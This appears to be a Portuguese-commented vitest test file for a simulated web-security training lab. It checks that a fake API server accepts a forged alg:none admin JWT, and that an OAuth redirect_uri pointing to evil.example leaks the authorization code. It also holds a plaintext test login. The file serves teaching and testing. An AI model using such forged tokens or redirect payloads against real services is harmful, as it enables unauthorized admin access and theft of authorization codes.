import { describe, expect, it } from 'vitest'
import { VirtualServer } from '../engine'
import { completedObjectiveIds } from '../objectives'
import apiTokensRaw from '../fixtures/api-tokens.json'
import type { TranscriptEntry, VirtualRequest, WebLabSpec } from '../types'

const spec = apiTokensRaw as unknown as WebLabSpec
// Token forjado alg:none com role:admin (assinatura vazia). A API o aceita por
// nao verificar a assinatura; aqui o match de header casa por igualdade exata.
const FORGED = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.'
// Token de usuario comum emitido pelo login (role:user).
const USER_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJqb2FvIiwicm9sZSI6InVzZXIifQ.c2lnbmF0dXJhLWZha2U'
const REDIRECT_EVIL = '/oauth/authorize?client_id=portal&response_type=code&redirect_uri=https://evil.example/callback'
const REDIRECT_OK = '/oauth/authorize?client_id=portal&response_type=code&redirect_uri=https://api-tokens.weblab.test/callback'

// Dirige uma sequencia de requisicoes pelo mesmo servidor (cookie jar
// compartilhado) e devolve o historico no formato que objectives.ts consome.
function drive(reqs: VirtualRequest[]): TranscriptEntry[] {
  const server = new VirtualServer(spec)
  const history: TranscriptEntry[] = []
  reqs.forEach((req, i) => {
    const res = server.handle(req)
    history.push({
      id: `req-${i}`,
      method: req.method,
      path: req.path,
      status: res.status,
      request_body: req.body,
      response_headers: res.headers,
      response_body: res.body,
      timestamp: i
    })
  })
  return history
}

describe('api-tokens WebLab', () => {
  it('JWT alg:none forjado e aceito e conclui o objetivo', () => {
    const history = drive([
      { method: 'GET', path: '/admin', headers: { Authorization: FORGED } }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('FLAG-ADMIN-JWT-NONE')
    const done = completedObjectiveIds(spec.objectives, history)
    expect(done.has('jwt-alg-none')).toBe(true)
    expect(done.has('oauth-redirect-uri')).toBe(false)
  })

  it('token de usuario comum nao libera a area admin nem conclui o objetivo', () => {
    const history = drive([
      { method: 'GET', path: '/admin', headers: { Authorization: USER_TOKEN } }
    ])
    expect(history[0]?.status).toBe(403)
    expect(history[0]?.response_body).not.toContain('FLAG-ADMIN-JWT-NONE')
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })

  it('sem cabecalho Authorization a area admin fica bloqueada', () => {
    const history = drive([
      { method: 'GET', path: '/admin' }
    ])
    expect(history[0]?.status).toBe(403)
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })

  it('redirect_uri sem allowlist entrega o code ao atacante e conclui o objetivo', () => {
    const history = drive([
      { method: 'GET', path: REDIRECT_EVIL }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('codigo entregue a https://evil.example')
    const done = completedObjectiveIds(spec.objectives, history)
    expect(done.has('oauth-redirect-uri')).toBe(true)
    expect(done.has('jwt-alg-none')).toBe(false)
  })

  it('redirect_uri valido nao vaza o code nem conclui o objetivo', () => {
    const history = drive([
      { method: 'GET', path: REDIRECT_OK }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).not.toContain('codigo entregue a https://evil.example')
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })

  it('login valido emite o token de usuario sem conceder admin', () => {
    const history = drive([
      { method: 'POST', path: '/login', body: { username: 'joao', password: 'joao123' } }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9')
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })

  it('credenciais invalidas sao rejeitadas', () => {
    const history = drive([
      { method: 'POST', path: '/login', body: { username: 'joao', password: 'errado' } }
    ])
    expect(history[0]?.status).toBe(401)
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })
})
